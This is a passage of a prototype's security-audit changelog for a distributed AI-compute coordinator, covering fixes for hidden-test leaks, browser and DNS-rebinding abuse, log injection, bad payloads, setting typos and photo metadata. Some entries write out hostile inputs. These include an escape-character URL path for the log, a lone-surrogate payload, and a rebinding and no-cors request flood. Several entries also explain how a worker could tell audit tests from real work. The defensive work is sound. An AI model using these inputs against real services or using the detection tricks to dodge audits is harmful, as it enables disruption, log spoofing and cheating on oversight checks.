- **Limits:** the check is only as good as the three warnings: under 20 normal jobs of a type it says nothing, and wording, language and topic still aren't checked. Normal work can change after a test is queued, so health still warns about open tests. Nothing in the ledger layout changed, no new setting. Software only, nothing ran on a GPU.

## Implemented: a warning when a hidden test's question is much longer than normal work's (0.5.90, `test-length-v1`)

Tested in software, through the real app. Thirty-eighth pass of the "code audit" item, picking up a limit 0.5.87 and 0.5.89 both wrote down: **the question's length.** Threat model #11 (challenge leak).

- **Found (old tree, in-process coordinator):** the standard form (`payload-form-v1`) keeps the prompt character for character, and the settings warnings only look at seed, `max_tokens`, timeout and model. So a question's length reaches every rig as typed. Replay: 30 normal `llm:generate` jobs with one-line questions of 20-90 characters, 10 hidden tests of 300-600 characters, every setting alike, one rig doing everything. A rig that sorted the question lengths it saw, cut at the biggest gap and called the smaller side "test" was **right 40 of 40** (10 of 10 tests, no normal job flagged), and operator health showed no warning.
- **Fix (`TaskExecutor.visible_measures`, `tasks.unlike_work_length`, `Ledger.test_lengths`):** operator health adds `hidden_test_lengths` and a warning when an open hidden test (queued, leased or still held) has a question length in characters (`prompt_chars`) or a number of lines (`prompt_lines`) more than **3 average gaps** below the shortest or above the longest that the newest 200 normal jobs of the same type use, once there are at least **20** of them. The gap is the average step between the *different* lengths seen: lengths repeat a lot, and counting repeats would make the range look tighter than it is. If normal work only ever uses one value (every question on one line), any other value stands out. Names the measure, never the length or the test. `demo:sha256` jobs have nothing to measure.
- **How often it's wrong:** question lengths have a long tail (most short, a few long). Drawn that way, a test written like normal work is flagged about **3%** of the time with 20 normal jobs and about **0.5%** with 200. Most of those are a question longer than any normal one seen so far, which no margin can rule out, so a false warning gets rarer as normal work piles up. A 300-600-character test among such questions is caught about 90-98% of the time; 600+ characters, over 99.9%.
- **Proof:** `tests/test_test_length.py` (14 tests), **13 fail on the old code** (the other one is the leak replay, which must still leak). Also: the same replay now warns about 10 tests naming `prompt_chars` only, and never prints a length; tests written like normal work raise nothing; much shorter counts too; a normal-length test on four lines is named `prompt_lines`; a template that keeps every question at 64-65 characters flags a 70-character test; exactly 3 gaps past the edge doesn't count, 3.1 does; 19 normal jobs is too few, 20 is enough; held tests count, finished and demo ones don't; only the newest normal work sets the lengths; one cause gives one warning (a long test here, an odd seed in `hidden_test_ranges`); the false-alarm rate measured over 4,000 tries. 16 deliberate breakages, **16 caught**.
- **Limits:** a warning, not a fix: the coordinator can't change the question without changing the job. A length *inside* normal work's range isn't checked, nor the wording, language or topic (a test pool all about boats among normal work about cooking is still a hint). Nothing in the ledger layout changed, no new setting. Software only, nothing ran on a GPU.

## Implemented: a warning when a hidden test's numbers come from another range (0.5.89, `test-range-v1`)

Tested in software, through the real app. Thirty-seventh pass of the "code audit" item, picking up a limit 0.5.87 wrote down: **settings drawn from a different range.** Threat model #11 (challenge leak).

- **Found (old tree, in-process coordinator):** `test-settings-v1` only warns about settings normal work keeps to a few values. When every normal job draws its own random seed, every seed is new, so it stays quiet. Replay: 30 normal `llm:generate` jobs with random seeds 1-1000, 10 hidden tests with seeds 5000-5999, one rig doing everything. A rig that sorted the seeds it saw, cut at the biggest gap and called the smaller side "test" was **right 40 of 40** (10 of 10 tests, no normal job flagged), and operator health showed no warning.
- **Fix (`tasks.outside_work_range`, `Ledger.test_ranges`):** operator health adds `hidden_test_ranges` and a warning when an open hidden test (queued, leased or still held) has a number setting (seed, `max_tokens`, `timeout_s`) more than **3 average gaps** below the lowest or above the highest value that the newest 200 normal jobs of the same type use. It only looks at settings normal work spreads out (the ones `test-settings-v1` skips), and only once there are at least **20** normal values to compare. Names the setting, never the value or the test.
- **How often it's wrong:** with 20 normal jobs, a test value drawn exactly the way normal work draws it is flagged about 0.6% of the time; with 200, about 0.07%. A test from the next range up (normal 1-1000, test 1500-2500) is caught more than 95% of the time with 20 normal jobs.
- **Proof:** `tests/test_test_range.py` (12 tests), **10 fail on the old code** (the other 2: the leak replay, which must still leak, and a case where the older warning is the right one). Also: the same replay now warns about 10 tests naming `seed` only; tests drawn like normal work raise nothing; below the range counts; exactly 3 gaps past the edge doesn't, 3.1 does; 19 normal jobs is too few, 20 is enough; few-value settings stay with the older warning; every odd setting named; held tests count, finished and demo ones don't; only the newest normal work sets the range; the false-alarm rate measured over 4,000 tries. 14 deliberate breakages, **14 caught**.
- **Limits:** a warning, not a fix: the coordinator can't change a test's seed without changing its right answer. A test value *inside* normal work's range but in a spot normal work never uses (normal seeds all even, test seed odd) isn't caught (since 0.5.104 it is: `test-grid-v1`, above), nor are the prompt's wording, language and length (length since 0.5.90: `test-length-v1`, above). Nothing in the ledger layout changed. Software only, nothing ran on a GPU.

## Implemented: hidden tests sent together come out at separate times (0.5.88, `test-spread-v1`)

Tested in software, through the real app and the real `challenge_pool` code. Thirty-sixth pass of the "code audit" item: **what a rig can tell from when a job was made.** Threat model #11 (challenge leak).

- **Found (old tree, in-process coordinator):** every job's public page shows the second it was made (`job_created`), and its signed deadline is that second plus a window it shares with normal work (`test-window-v1`). Normal work arrives whenever submitters send it. `challenge_pool issue --count N` sends its N tests back to back, so they were all made within a second or two. Replay: 30 normal jobs at random times 20-120 s apart, one `issue --count 10` in the middle, one rig doing every job as it came. A rig that called any job made within a second of another job "test" was **right 40 times out of 40** (10 of 10 tests, no normal job wrongly flagged).
- **Fix:** a new hidden test is stored *held*, the same way re-checks have been since 0.5.71 (`recheck-release-v1`): no public `job_created` (only a private `test_held` event), not on the public job page, not in the public counts, nobody can take it, and it doesn't expire while it waits. Each test waits its own random whole number of seconds between `TEST_DELAY_MIN_SECONDS` and `TEST_DELAY_MAX_SECONDS` (60-600 when the coordinator starts normally; `Settings` built in code, as in tests and the in-process rehearsal, start at 0 = off; `TEST_DELAY_MAX_SECONDS=0` alone turns it off). The release timer that brings out re-checks then brings it out: its life (`created_at`, `job_created`) starts then, and its deadline is counted and signed again from then. A test aimed at a rig or a tier is assigned when it comes out, not when you send it. Everything else is as before: the revealed-test check (`test-reuse-v2`) still refuses a known input when you send it, and a period with a held test can't be shared yet (`still queued`).
- **Operator view:** the reply to `POST /v1/challenges` adds `release: {rule, held_seconds}` (`assigned_worker` is empty for a held aimed test). Operator health adds `hidden_tests.waiting_for_release` and `hidden_tests.release_overdue` with a warning if the release timer isn't running; `audits.waiting_for_release` now counts re-checks only; a held aimed test isn't reported as "waiting for a rig"; `hidden_test_windows` and `hidden_test_settings` include held tests (the window measured from the release).
- **Proof:** `tests/test_test_spread.py` (15 tests). With only the two new settings added to the old code, **11 fail**; the other 4 are the leak replay with the hold off (it must still leak), two settings checks, and a sharing rule that already held. The same replay with the hold on: **0 of 10 tests spotted**, 0 normal jobs flagged. Also: held out of sight, a fresh signed deadline at release, random waits within the limits, aimed tests (one rig and a tier) assigned at release, hold off queues at once, a revealed test still refused, a late release warned about, the window and settings warnings seeing held tests, settings defaults and refusals. 16 deliberate breakages of the new code, all caught.
- **Limits:** this stops a batch from showing as a batch. It doesn't make tests arrive *when normal work does*: they now come out at random times. If normal work only ever arrives in big bursts (one script sending 50 jobs at once), a lone job between bursts is still a hint. Tests now reach rigs 1-10 minutes after you send them; a test aimed at one rig waits for that rig as before. Nothing in the ledger layout changed (the `release_at` column already existed). Software only, nothing ran on a GPU.

## Implemented: every AI job is signed in one standard form (0.5.87, `payload-form-v1`, `test-settings-v1`)

Tested in software, through the real app and the real `challenge_pool` code. Thirty-fifth pass of the "code audit" item: **what a job's payload text gives away besides its prompt.** Threat model #11 (challenge leak).

- **Found (old tree, in-process coordinator):** a rig gets each job's `payload` exactly as the coordinator signed it, and it was signed exactly as the job's creator wrote it. So the creator's tool showed through: Python's `json.dumps` writes `{"model_id": "m", "prompt": ...}` with spaces after `:` and `,` and `\u00e9` for `é`; `jq -c` and JavaScript write it compact with the letter itself; a hand-written file may leave `timeout_s` out or put the keys in another order. Hidden tests come from the operator's private pool and normal work from submitters' scripts. Replay: 30 normal jobs from a Python script, 10 hidden tests from a pool file written compact. A rig that cut the prompt out of each payload and called the rarer leftover "test" was **right 40 times out of 40** (10 of 10 tests, no normal job wrongly flagged), before running anything.
- **Fix (`tasks.TaskExecutor.standard_form`, used by `POST /v1/jobs` and `POST /v1/challenges`):** every new `llm:generate` payload is rewritten before it is checked against its deadline, stored and signed: all five keys in the fixed order `model_id, prompt, max_tokens, seed, timeout_s`, settings left out written in with their defaults (64, 0, 60), no spaces, letters written as themselves (only quotes, backslashes and control characters escaped, as JSON requires). The prompt is kept character for character, and the rewritten payload means exactly the same job (`validate` gives the same result). The reply (`payload`, `payload_hash`) shows the signed form. Re-checks copy it from their original as before. A payload that goes over the 4,096-character limit once its settings are written in is refused (`422`, "standard form") instead of being stored over the limit. `demo:sha256` payloads aren't touched: that task hashes the text byte for byte, so the text *is* the input.
- **What the form can't hide (`test-settings-v1`):** seed, `max_tokens`, timeout and model change the answer, so the coordinator can't copy them from normal work the way it copies a deadline. Operator health adds `hidden_test_settings` and a warning when an open hidden test uses a value that none of the newest 200 normal jobs of the same type uses, **for a setting normal work keeps to a few values** (each value used at least twice on average). If every normal job has its own seed, any seed looks normal and none is flagged; if normal work always uses seed 0, a test with seed 7 is. The warning names the setting, never the value or the test.
- **Proof:** `tests/test_payload_form.py` (28 tests), **24 fail on the old code** (the other 4: a job already written in the standard form, bad payloads still refused, and two cases where no warning is due): the 40-job replay through the real pool (one form after, no test spotted), six ways of writing the same job all signed as one (and the signature still checks), tests and normal jobs rewritten alike, defaults written in, nine awkward prompts (accents, emoji, newlines, quotes, control characters, U+2028, full-width letters) kept exactly and stable when rewritten twice, demo payloads untouched, the length limit, a test stored by an older coordinator still recognised once a ledger copy reveals it, and the settings warning (open tests only, same type only, random seeds not flagged, one normal job not enough, names but no values). Two older tests changed: `tests/test_audits.llm_payload` now writes the standard form (so re-checks can be compared to it directly), and in the near-copy test a payload with only its keys reordered is now "this exact input" instead of a near copy, because after the rewrite it is. 14 deliberate breakages of the new code, all caught (one only after adding a check that letters stay letters).
- **Limits:** this hides how a job was *written*, not what it asks. The prompt's own wording, language and length can still differ between your tests and normal work, and settings drawn from different ranges (normal seeds 1-1000, test seeds 5000+) aren't caught by the warning (since 0.5.89 they are: `test-range-v1`, above). Jobs queued before 0.5.87 keep the form they were sent in. Nothing in the ledger layout changed. Software only, nothing ran on a GPU.

## Implemented: hidden tests' deadlines look like normal work (0.5.86, `test-window-v1`)

Tested in software, through the real app and the real `challenge_pool` code. Thirty-fourth pass of the "code audit" item: **what a rig can tell from the deadline of the job it's handed.** Threat model #11 (challenge leak).

- **Found (old tree, in-process coordinator):** every job carries its deadline (`expires_at`) under the signature, and the public job page shows `expires_at` and the `job_created` time, so anyone can work out a job's *window* (deadline minus creation time). Normal jobs get the `ttl_seconds` their creator sends (300 s by default). The private pool (`challenge_pool issue` and `issue-leads`) always sent **600 s**. With normal work at the API default and hidden tests at the pool's default, one rig guessed "hidden test" whenever the window wasn't 300 s: **right 40 times out of 40** (20 of 20 tests spotted, no normal job wrongly flagged), before running anything. The signed deadline alone gave the same answer (time left when the job is handed out), without the job page. Any fixed window the operator picked had the same problem unless it happened to match the submitter's.
- **Fix:** `POST /v1/challenges` now treats `ttl_seconds` as optional. Left out, the coordinator copies the window of a random one of the newest 200 **normal** jobs of the same task type (repeats kept, so a window normal work uses 60% of the time is picked about 60% of the time), skipping windows too short for this test (`lease-fit-v1`). Re-checks and other hidden tests are never copied. With no normal work of that type yet, it uses the normal default (300 s, or the shortest that fits). A number you send is used as before. The operator-only reply says which (`deadline_window`: `copied-from-normal-work`, `default-no-normal-work` or `as-asked`). `challenge_pool issue|issue-leads` send no window unless you pass `--ttl`.
- **Operator health** adds `hidden_test_windows` and warns about open hidden tests whose window none of the newest 200 normal jobs of the type has, and about open tests of a type with no normal work at all (then every job of that type a rig sees is a test).
- **Proof:** `tests/test_test_window.py` (16 tests), **14 fail on the old code**: the 40-job leak replayed through the real pool code (all windows now 300 s for both kinds), the signed deadline, the pick following normal work's mix (400 picks), only the newest 200, too-short windows skipped, same task type only, tests and re-checks never copied, an asked window used, still checked and warned about (and the warning gone once the test is done), nothing about the rule reaching rigs or public pages, and the pool and its command line sending no window by default. 16 deliberate breakages of the new code, all caught (one only after adding the command-line test).
- **Limits:** it hides the window, not everything: a test still arrives when you send it (if normal work only comes at fixed times, a job in between is a hint), and two colluding rigs can still compare prompts. If normal work of a type uses one unusual window per job, a copied window repeats one of them. Coordinators older than 0.5.86 give a test with no `ttl_seconds` their old default (300 s), which can be too short for an AI test; it is then refused (`422`) and goes back into the pool. No ledger layout change. Software only.

## Implemented: web pages in a browser can't use the coordinator (0.5.85, `browser-guard-v1`)

Tested in software, with a real Chromium against a real uvicorn coordinator (before and after) and through the real app. Thirty-third pass of the "code audit" item: **what a web page open in a browser on the same machine can do to the coordinator.** Nothing in the coordinator is meant for a browser, but a browser is often open on the rig or the operator's computer, and any page in it can send requests to `http://127.0.0.1:8000`.

- **Found (old tree, real Chromium, real uvicorn):** (1) a page whose own name was pointed at 127.0.0.1 (the "DNS rebinding" trick; Chromium's `--host-resolver-rules` stood in for the attacker's DNS) talks to the coordinator as if it were its own site: it sent 10 wrong operator tokens and the operator's own tool on that machine then got `429` *with the right token* for 10 minutes. (2) A page on another site, with no trick at all, fired 400 plain `fetch(..., {mode: "no-cors"})` requests in about a second; the next request from a worker on the same machine got `429`. Neither needed a key or token, and the page never had to read a reply.
- **Fix (`app/browser_guard.py`, checked first in the request logger, before anything is counted):** the `Host` header must be an IP address (`127.0.0.1`, `[::1]`, `192.168.1.20`), `localhost` or a name ending in `.localhost`, or a name listed in the new **`ALLOWED_HOSTS`** setting; otherwise `421` with a message naming `ALLOWED_HOSTS`. A request a browser marks as coming from another site (`Sec-Fetch-Site: cross-site` or `same-site`, or an `Origin` that isn't this coordinator's own address, including `null` and other ports on the same machine) gets `403`. `Host`, `Origin` or `Sec-Fetch-Site` sent twice gets `400`. Refused requests are logged (reason, host made screen-safe) and counted on `/v1/operator/health` (`browser_guard`, plus a warning), but never counted against the address. `/health` is exempt. Typing an address into the address bar or a page served by the coordinator itself still works. The worker now prints the coordinator's message when its very first request is refused, so a rig using an unlisted name sees "add the name to ALLOWED_HOSTS" instead of a bare `(421)`. The `rehearsal --local` coordinator now uses `127.0.0.1` instead of the test client's made-up name `testserver`.
- **`ALLOWED_HOSTS`:** names only, comma-separated, no `http://` or port; case and a trailing dot don't matter; `*` and wildcards are refused; IP addresses are always allowed and need no entry. Leave it empty while rigs use `127.0.0.1` or the coordinator's IP address. Behind an https proxy reached as `coord.example.org`, list that name (the proxy must pass the original `Host` on, which Caddy does by default; with nginx use `proxy_set_header Host $host;`, or the proxy's own `127.0.0.1:8000` reaches the coordinator, which is allowed too).
- **Proof:** `tests/test_browser_guard.py` (52 tests), **40 fail on the old code** (the other 12 check that workers, tools and the operator's own browser are unaffected, and the parser on its own): both attacks replayed with the headers a browser sends, every refused `Host` and `Origin` shape, names in `ALLOWED_HOSTS`, the https-proxy case, the health page, the log line, the setting, a real uvicorn server, and the worker's message. The real-Chromium script run again after the fix: the page's 10 tokens got `421` and the operator tool `200`; the 400 cross-site requests got `403` and the worker `200`. 17 deliberate breakages of the new code, all caught.
- **Limits:** this stops web pages, not programs. Anything already running on the machine can send what a worker can, as before. Very old browsers that send neither `Sec-Fetch-Site` nor `Origin` can still fire plain GET requests at the coordinator's IP address (the rebinding trick is refused for them too). Recent Chrome also asks before a public site may reach this machine ("local network access"); other browsers don't always. Nothing ran on a GPU.

## Implemented: a setting name nobody reads (0.5.84, `settings-names-v1`)

Tested in software, with real `.env` files through the real `config.get_settings()` and worker start-up. Thirty-second pass of the "code audit" item: **what happens to a setting whose name is written wrong.**

- **Found (old tree, one `.env`, coordinator started fine, no warning except one python-dotenv line):** settings are read by name, so a name nobody asks for was ignored. `POINTS_TABLES=` (one letter extra) left job points to whoever queues the job; `COORDINATOR_HANDOVER_PUBLIC_KY=` meant key handovers no longer needed the offline key; `TIEBREAK_DECIDE=`, `REWARD_SCORE=`, `RECHECK_DELAY_MAX=0` and `auditor_pick=` (names are case-sensitive) all stayed at their defaults; `RATE_LIMIT_PER_MINUTE=60` near the top was undone by a forgotten `RATE_LIMIT_PER_MINUTE=0` further down (python-dotenv keeps the **last** line); `TRUSTED PROXIES=` (a space) was skipped. On a rig, `BNH_COORDINATOR_KY=` was ignored too, so the worker trusted whatever coordinator key it was shown first.
- **Fix (`app/settings_names.py`):** one list of every name any part of the prototype reads (coordinator, worker, tools), plus GPU driver options (`MESA_*`, `RADV_*`, `GGML_VK_*`, `VK_*`) that may be set on purpose. The coordinator (`get_settings`) and the worker (`demo_worker`) **refuse to start**, listing every problem at once, when `.env` has a line python-dotenv can't read, a name written twice, or a name that isn't a setting but looks like one (same letters in another case, a close spelling, or a known name with its last word cut off: `LEASE`, `DISK_RESERVE`). They **warn** (log line, the worker's terminal, and the operator health page) about other unknown names in `.env`, a typo-like name in the environment (other programs put names there, so it can't refuse), and a setting in `.env` that the environment overrides (python-dotenv never replaces a value already set, e.g. by a systemd unit, so editing `.env` did nothing). Messages show names and line numbers, never values, and names are cut to printable ASCII.
- **Proof:** `tests/test_settings_names.py` (67 tests): 12 typos that each used to switch something off, a name twice, an unreadable line, all problems in one message, no values in messages, hostile characters in names, `.env.example` starting cleanly, comments/`export`/driver options accepted, each warning, the health page, the worker stopping **before** it contacts the coordinator. Two tests keep the list honest: every name the code reads (found by reading the source) and every name in `.env.example` must be on it. 35 common environment names (including GitHub Actions') are not mistaken for typos. **28 fail on the old code** (the rest test the new module alone); 18 of 18 deliberate breakages caught.
- **Limits:** a typo in a *value* (`AUDITOR_PICK=trusted-frist`) was already refused by each setting's own check; this is about names. A name that is unknown and not close to any setting (`MY_NOTES`) is only a warning. Other tools (`publish_report`, `rewards`) read `BNH_COORDINATOR_KEY` from the environment only, as before.

## Implemented: a stopped worker no longer leaves llama-cli running (0.5.83, `child-stop-v1`)

Tested in software, with real processes and a fake llama-cli. Thirty-first pass of the "code audit" item: **what happens to the program a worker starts when the worker itself is stopped.**

- **Found (old tree):** llama-cli (worker) and the test command (`app.gpu_run`) run in their own process group, so a timeout stops all of it, but only Ctrl-C was handled. After `kill <worker>` (SIGTERM), a closed terminal or dropped SSH session (SIGHUP), or `kill -9` / the out-of-memory killer (SIGKILL), the worker was gone and llama-cli **kept running**, keeping the card and its VRAM busy for the next job, and the hidden test's prompt file stayed in /tmp. `gpu_run` stopped the same way wrote no report and left its test running.
- **Fix (`app/child_guard.py`):** on Linux the child is started with "kill me when my parent ends" (`PR_SET_PDEATHSIG = SIGKILL`; it exits before running anything if the parent is already gone), which covers `kill -9` and crashes. `demo_worker.main` and `gpu_run.main` turn SIGTERM and SIGHUP into the same clean stop as Ctrl-C: llama-cli's process group stopped, prompt file deleted, `gpu_run`'s report still written (marked stopped early). The worker prints `Stopped (SIGTERM)...` and exits 143 (129 for SIGHUP, 130 for Ctrl-C). A signal set to "ignore" is left alone, so `nohup python demo_worker.py` survives a closed terminal.
- **Proof:** `tests/test_child_stop.py` (16 tests): a helper process runs the real `llm_runner.run`, `demo_worker.main` or `gpu_run.main` with a fake that records its pid; the test stops the helper with each signal and checks the fake is gone, the prompt deleted, the report written, the exit code and message; one test reads `PR_GET_PDEATHSIG` from inside the child. **11 fail on the old code**; 16 of 16 deliberate breakages caught.
- **Limits:** on `kill -9` the prompt file is still left (nothing gets to run; the folder is owner-only). Linux only. Under systemd the default `KillMode=control-group` already stopped everything, so this mattered for workers run by hand, in tmux/screen, over SSH or from scripts. No GPU.
- **A gap, closed in 0.5.146 (`stop-gap-v1`):** both `llm_runner.run` and `gpu_run.run` started the program *before* the `try` that handles a stop, then started their output-reader thread(s). A stop (SIGTERM, SIGHUP, Ctrl-C) landing in that gap, which can last a while on a busy CPU, skipped the proper stop: the die-with-parent backstop still killed the program itself, but **not anything it had started** (its process group), and `gpu_run` printed "stopped before the test started; no report written" although the test had started. Found as a 1-in-a-full-run failure of `test_gpu_run_stop_signal_stops_the_test_and_still_writes_the_report` under 4 parallel test processes on 2 cores. The program is now started inside the `try`, and a reader thread that never started isn't waited for. Proof: `test_a_stop_just_after_the_gpu_program_started_still_stops_it_properly` (worker and `gpu_run`) holds the gap open on purpose and has the fake start a helper of its own; **both fail on 0.5.145** (the helper keeps running), both pass now. Left: a stop inside `subprocess.Popen` itself (between the program's start and Popen handing it back) still relies on the backstop alone; that window ends before the program runs any code of its own.
- **The last gap, closed in 0.5.299 (`start-gap-v1`):** a stop landing *inside* `subprocess.Popen`, after the program had started but before `Popen` handed the object back, came out of `Popen` itself, so the clean-up never had the object. Shown on 0.5.297 for `llm_runner`, `gpu_run`, `llm_device_check` and `hw_inventory`, with Ctrl-C and SIGTERM: the program and the helper it started kept running (8 of 8), and `gpu_run` wrote no report. `child_guard.held_stops()` now holds Ctrl-C, SIGTERM and SIGHUP for those few milliseconds and hands each one on to the old handler once the object is set, inside the `try` that stops the group (ignored and system-default signals untouched; nothing off the main thread). Proof: `tests/test_start_gap.py` (32 tests) wraps `Popen.__init__` to send the stop at exactly that moment; a tripwire fails if a new process-group `Popen` is outside the hold. Limits: Linux only for the process checks; a program that leaves its process group (`setsid`) still isn't followed.

## Implemented: what strangers can put in the coordinator's log (0.5.82, `log-screen-v1`)

Tested in software, plus a real uvicorn coordinator before and after. Thirtieth pass of the "code audit" item: **the coordinator's own log, and who writes the text in it.** The 0.5.61 pass (`operator-screen-v1`) cleaned the operator's text views and said "JSON output doesn't need it". For the log, that was only half true.

- **Found (old tree, real uvicorn, default `LOG_FORMAT=json`):** every request gets a log line with its URL path, and anyone who can reach the coordinator picks that path, with no key or token; uvicorn decodes `%xx` before the app sees it. `GET /v1/jobs/%C2%9B2J%E2%80%AEevil%E2%80%A8%C2%85x` (a 404) wrote the 8-bit CSI byte (U+009B, starts an escape code on some terminals), a right-to-left override (the rest of the line, status included, displays backwards), a Unicode line separator and NEL (line breaks to many log viewers and to Python's `splitlines`) **raw** into the log. JSON escapes ESC and line feeds, but the formatter used `ensure_ascii=False`, so everything above U+007F went out as is. `LOG_FORMAT=text` quoted field values safely but printed exception text raw.
- **Fix (`app/observability.py`):** JSON lines are written with `ensure_ascii=True`, so a log line is plain printable ASCII and `json.loads` still gives back exactly what was sent (the operator can see a hostile path, it just can't act on the screen). Text lines also clean the message and exception text (anything non-ASCII or non-printable becomes `?`) and indent every traceback line, so a line break inside an exception message can't start a fake log line.
- **Proof:** `tests/test_log_screen.py` (19 tests): the real app with an anonymous hostile path, every `bnh` line of hostile requests in both formats, each of 13 characters (CSI, NEL, U+2028/9, right-to-left and isolate marks, zero-width space, BOM, file separator, ESC, bell, line feed) in a field, a list, a dict key, the message and an exception. **14 fail on the old code**; the other 5 are characters JSON already escaped, kept so they stay escaped. 10 deliberate breakages, all caught. On a real uvicorn after the fix: 0 non-ASCII bytes in either log format.
- **Limits:** non-ASCII text you'd want to read (an emoji in a label) now shows as `\u26f5` in the raw log; any JSON reader turns it back. Files the GPU tools write from your own card's sysfs still keep non-ASCII as is (your own machine's data, not strangers'). uvicorn's own lines (start-up, errors) aren't ours; its access log is off (`--no-access-log`) and quotes paths anyway.

## Implemented: one person typed two ways is one owner (0.5.79, `owner-name-v1`)

Tested in software only. Twenty-seventh pass of the "code audit" item: **does "one owner never checks itself" survive the operator typing a name two ways?** The owner label is typed by hand each time a code is made.

- **Shown before the fix** (in-process coordinator): codes for `Alice` and `alice` gave two rigs the coordinator treated as different people; the second was handed the hidden re-run of the first's AI result (`200`) and its agreeing answer marked it `confirmed`, and the consistency check saw nothing. `bob-smith`, `bob_smith` and `bob.smith` were three owners. A published ledger copy labelled `Alice` and `alice` as `owner-1` and `owner-2`. A new rig could register as `WK-A`, `wk_a` or `wka` beside `wk-a`. Also found: the copy relabelled owners with one `UPDATE` each, so a real owner called `owner-1` was merged with whoever got that label first.
- **The rule** (`app/owners.py`): labels are saved in lower case (API reply and CLI print the saved label). A new label that matches a *different* existing one (registered rigs or codes) once `.`, `_`, `-` are dropped is refused: `422` or CLI exit 2, "owner looks like the existing owner 'bob-smith' ... Use exactly that name if it's the same person, or a clearly different one". The check runs inside the same database transaction as the insert. Every owner comparison in the ledger (auditor pick, claim, consistency check) uses `lower()`, so ledgers written before this change are covered without rewriting rows; an audit that older code already assigned to a same-owner rig is not handed to it. At registration, a new worker id matching an existing one once letter case and `. _ - :` are ignored gets `409` ("looks like the existing worker 'wk-a'"), and the enrollment code stays unused. Ledger copies group owners by lower case and relabel row by row. Names in messages are printable ASCII and cut short.
- **Proof:** `tests/test_owner_names.py` (20 tests); 18 fail on the old code (the other 2 test the new helper itself). 14 deliberate breakages of the new code, all caught (the first try missed removing the claim's own check, so a test now covers an audit older code already assigned).
- **Limits:** look-alike letters and digits (`0`/`o`, `1`/`l`; caught since 0.5.102, `owner-name-v2`, see above; letters from other alphabets can't be used at all, since labels and ids are plain ASCII), spelling variants and one person under two real names are not caught; labels are still only as good as the operator's hand-out. A ledger copy made by older code from a ledger holding `Alice` and `alice` would label them apart, so `ledger_copy compare` against a new copy would report a changed owner shape (no copies have been published yet).


Tested in software only. Twenty-sixth pass of the "code audit" item: **can a job the coordinator accepted and signed still stop the worker?** The worker trusts a signed job, so anything the coordinator lets through reaches every rig.

- **Shown before the fix** (in-process coordinator and `demo_worker.run_job` with a fake llama-cli): an `llm:generate` payload whose prompt held a lone surrogate (the JSON escape `\ud800` with no partner, which decodes in Python but can't be written as UTF-8) got `200` from `POST /v1/jobs` and `/v1/challenges` and was signed; the worker then crashed with `UnicodeEncodeError` writing the prompt file, so each rig that took the job stopped, until the job ran out of attempts. Unknown keys were ignored without a word (`"max_token": 200` ran with the default 64; `"temperature": 0.8` looked like a setting but did nothing). A key written twice was accepted (Python keeps the last copy; another reader may keep the first). `validate` let `RecursionError` (a payload nested 4,000 deep) and `ValueError` (a 5,000-digit number) out instead of `TaskError`.
- **The rule** (`tasks.LlmGenerateTask.validate`): only `model_id`, `prompt`, `max_tokens`, `seed`, `timeout_s`, each at most once; the prompt must be valid text; every problem is a `TaskError`, so `422` with a short reason at the coordinator (key names printable ASCII, cut to 40 characters) and "Could not run job ..." at the worker, which skips the job instead of crashing. `llm_runner.run` also refuses an unwritable prompt itself (`RunError`). `challenge_pool add` refuses a payload or expected answer that isn't valid text, for every task type, because `issue` crosses a test off before sending it. The input fingerprint never raises on such text either.
- **Proof:** `tests/test_llm_payload.py` (42 tests, Python 3.13 and 3.11); 29 fail on the old code. 12 deliberate breakages of the new code, all caught.
- **Limits:** jobs already queued with an extra key are now refused by updated workers (the lease runs out and the job ends `failed`); no ledger with real jobs exists yet. Control characters and NUL in a prompt are still allowed (llama-cli reads them from the file; the operator's screen views already clean them). `demo:sha256` payloads were already safe: the API refuses lone surrogates in plain text fields.

## Implemented: hidden data removed from Meme Lab gallery pictures (0.5.75, `meme-gallery-v1`)

Tested in software only. Twenty-third pass of the "code audit" item: **what does a picture from a stranger carry when it goes public?** The Meme Lab form takes a picture straight from someone's phone. Approved ones go into `assets/memes/`, which is public on the site and on GitHub (and stays in git history).

- **Shown before the fix** (old tree): a phone-style JPEG with EXIF GPS, camera make and model, date, XMP holding a `C:\Users\<real name>` path, a comment and 5 KB of "motion photo" data after the end of the picture, saved into `assets/memes/` and listed in `gallery.json`, passed `site_check static`, `a11y_check` and the page tests (all exit 0). A file in the folder that wasn't listed (a stray `.DS_Store`) would also have been served.
- **The tool:** `python -m app.meme_gallery add FILE --name NAME --alt "..." [--credit "..."]` reads the file (regular file, at most 8 MiB, no pipes), walks its parts (no image library, nothing decoded), keeps only what a viewer needs to draw it (pixels, palette, transparency, colour profile, animation timing and looping), writes the cleaned copy as `NAME.png|jpg|gif|webp` by what the file really is, and adds the entry. It never overwrites, refuses to add to a gallery that already fails the check, and notes when a photo was marked as turned.
  - **Removed:** EXIF (PNG `eXIf`, JPEG APP1, WebP `EXIF`), XMP, IPTC/Photoshop (APP13), MPF picture lists, comments, PNG `tEXt`/`zTXt`/`iTXt`/`tIME`, JFIF/JFXX preview copies, unknown extra parts, and anything after the end of the picture. WebP's "has EXIF/XMP" flags are cleared.
  - **Refused:** not PNG/JPEG/GIF/WebP, cut off or damaged (PNG checksums checked), an unknown *required* PNG part, over 8192 px a side or 40 megapixels, over 2,000 frames.
- **The check:** `python -m app.meme_gallery check` (a CI step, and a test on the real folder) fails on any picture with hidden data, any file not listed (or listed twice, missing, a link, or with the wrong extension), unknown fields, control or invisible characters, alt text over 300 or a credit over 60 characters, or more than the 60 memes the page shows. `inspect FILE` shows what a picture carries without changing anything.
- **Proof:** `tests/test_meme_gallery.py` (78 tests, built from small real pictures with the hidden data added by hand, plus 3,000 seeded damaged copies). Outside the suite: 15 real files made with Pillow, ffmpeg and ImageMagick (EXIF with GPS, XMP, ICC profiles, CMYK, greyscale, progressive JPEG, APNG, animated WebP and GIF, a motion-photo tail): every frame decodes pixel-identical after cleaning, Pillow finds no EXIF, XMP or text left, and all 15 open in Chromium and ImageMagick at the right size; 30,000 random damaged copies gave no crash (worst 4 ms), and cleaning twice never changes anything; an 8 MB worst-case file takes about 0.5 s. 18 deliberate breakages of the new code, all caught.
- **Limits:** it can't see what is *in* the picture (a face, a street sign, a username in a screenshot, a reflection); that is the owner's look. It doesn't clean pictures already in git history. A JPEG the camera marked as turned shows turned once that note is gone, so rotate it first. CI is a check on pull requests and pushes, not a block on a push straight to `main`.

## Implemented: tools that write a record refuse a backup (0.5.73, `ledger-role-v1`)

